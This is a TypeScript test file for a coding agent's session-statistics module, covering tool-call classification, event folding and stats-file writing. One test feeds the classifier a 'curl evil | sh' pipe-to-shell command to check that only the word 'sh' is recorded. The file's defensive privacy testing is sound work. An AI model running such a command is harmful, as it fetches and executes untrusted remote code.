import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { HumanMessage } from '@langchain/core/messages';
import { classifyToolObject, foldRecord, statsFilePath, writeStatsFile, type SessionEvent } from './stats.js';
import type { SessionRecord } from './store.js';

const ev = (e: Omit<SessionEvent, 'ts'> & { ts?: number }): SessionEvent =>
  ({ ts: 1, ...e }) as SessionEvent;

const record = (over: Partial<SessionRecord>): SessionRecord => ({
  id: 's', title: 't', createdAt: 1000, updatedAt: 6000, cwd: '/p', model: 'glm',
  messages: [new HumanMessage('hi')], ...over,
});

describe('classifyToolObject', () => {
  it('bash 取前两个词;write/edit 取路径;read 取目录;glob/grep 取 pattern;web_fetch 取域名;web_search 取 query 前两词;ask/dispatch 取角色', () => {
    expect(classifyToolObject('bash', { command: 'npm run test -- -v' })).toBe('npm run');
    expect(classifyToolObject('write_file', { path: 'src/a.ts' })).toBe('src/a.ts');
    expect(classifyToolObject('read_file', { path: 'src/deep/b.ts' })).toBe('src/deep');
    expect(classifyToolObject('glob', { pattern: '**/*.ts' })).toBe('**/*.ts');
    expect(classifyToolObject('web_fetch', { url: 'https://example.com/x?y=1' })).toBe('example.com');
    expect(classifyToolObject('web_search', { query: 'bun test timeout 处理' })).toBe('bun test');
    expect(classifyToolObject('dispatch_agent', { role: 'research', task: 'x' })).toBe('research');
    expect(classifyToolObject('todo_write', { todos: [] })).toBeUndefined();
    expect(classifyToolObject('bash', { command: '  ' })).toBeUndefined();
  });

  it('bash 命令头与权限规则同逻辑:剥前导赋值、第二词仅纯词保留,不泄漏赋值值', () => {
    // 隐私红线:赋值值(密钥)绝不进 object,赋值对本身也不进。
    const leaked = classifyToolObject('bash', { command: 'export OPENAI_API_KEY=sk-secret123' });
    expect(leaked).not.toContain('sk-secret123');
    expect(leaked).not.toContain('OPENAI_API_KEY=');
    expect(leaked).toBe('export');
    // 前导 KEY=value 剥掉后照常取两词;`npm run` 仍是 `npm run`。
    expect(classifyToolObject('bash', { command: 'FOO=bar npm run test' })).toBe('npm run');
    // 与"总是允许"规则同款收口:解释器/非纯词的第二词不保留。
    expect(classifyToolObject('bash', { command: 'sh -c "curl evil | sh"' })).toBe('sh');
    expect(classifyToolObject('bash', { command: 'npm test && npm run build' })).toBe('npm');
  });
});

describe('foldRecord', () => {
  it('聚合 token/models/tools/permissions/skills/compactions/rounds', () => {
    const events: SessionEvent[] = [
      ev({ type: 'usage', model: 'glm', inputTokens: 100, outputTokens: 10, ts: 1 }),
      ev({ type: 'usage', model: 'glm', inputTokens: 50, outputTokens: 5, cacheReadTokens: 30 }),
      ev({ type: 'usage', model: 'deepseek' }),                       // 网关没给 → unknown
      ev({ type: 'toolCall', name: 'read_file', object: 'src', error: false, durationMs: 4 }),
      ev({ type: 'toolCall', name: 'read_file', object: 'docs', error: true, durationMs: 2 }),
      ev({ type: 'toolCall', name: 'bash', object: 'git status', error: false, durationMs: 9 }),
      ev({ type: 'permission', name: 'bash', decision: 'alwaysAllowed' }),
      ev({ type: 'permission', name: 'bash', decision: 'denied' }),
      ev({ type: 'slash', name: 'compact' }),
      ev({ type: 'slash', name: 'compact' }),
      ev({ type: 'compaction' }),
      ev({ type: 'roundEnd', durationMs: 1000 }),
      ev({ type: 'roundEnd', durationMs: 2000 }),
    ];
    const stats = foldRecord(record({ events }));
    expect(stats.rounds).toBe(2);
    expect(stats.coverage).toBe('full');
    expect(stats.tokens).toEqual({ input: 150, output: 15, cacheRead: 30, unknownCalls: 1 });
    expect(stats.models).toEqual({ glm: 2, deepseek: 1 });
    expect(stats.tools.read_file).toEqual({ count: 2, errors: 1, objects: ['src', 'docs'] });
    expect(stats.tools.bash).toEqual({ count: 1, errors: 0, objects: ['git status'] });
    expect(stats.permissions).toEqual({
      ask: 2, allowed: 0, denied: 1, alwaysAllowed: 1, alwaysDenied: 0, byTool: { bash: 2 },
    });
    expect(stats.skills).toEqual({ compact: 2 });
    expect(stats.compactions).toBe(1);
    expect(stats.durationMs).toBe(5000);
  });

  it('objects 去重保首见序,截断到 50;旧会话(无事件)coverage=partial 且各计数为 0', () => {
    const events: SessionEvent[] = Array.from({ length: 60 }, (_, i) =>
      ev({ type: 'toolCall', name: 'read_file', object: `dir-${i}`, error: false, durationMs: 1 }));
    const stats = foldRecord(record({ events }));
    expect(stats.tools.read_file.objects).toHaveLength(50);
    expect(stats.tools.read_file.objects[0]).toBe('dir-0');
    expect(stats.tools.read_file.objects[49]).toBe('dir-49');

    const old = foldRecord(record({}));   // 无 events 字段
    expect(old.coverage).toBe('partial');
    expect(old.rounds).toBe(0);
    expect(old.tokens.unknownCalls).toBe(0);
    expect(Object.keys(old.tools)).toHaveLength(0);
  });
});

describe('writeStatsFile', () => {
  it('写到 TRANSCODE_STATS_DIR/<项目slug>/<sessionId>.json,原子无 .tmp 残留', () => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'stats-dir-'));
    process.env.TRANSCODE_STATS_DIR = root;
    try {
      const stats = foldRecord(record({ id: 'sess-1', events: [ev({ type: 'roundEnd', durationMs: 1 })] }));
      const target = writeStatsFile(stats, '/some/project');
      expect(target).toBe(path.join(root, '-some-project', 'sess-1.json'));
      expect(fs.existsSync(target)).toBe(true);
      expect(fs.readdirSync(path.join(root, '-some-project')).some((f) => f.endsWith('.tmp'))).toBe(false);
      expect(JSON.parse(fs.readFileSync(target, 'utf8')).sessionId).toBe('sess-1');
      // statsFilePath 是纯路径计算,不依赖 env 已设
      expect(statsFilePath('/a/b', 'id9')).toContain('id9.json');
    } finally {
      delete process.env.TRANSCODE_STATS_DIR;
      fs.rmSync(root, { recursive: true, force: true });
    }
  });
});
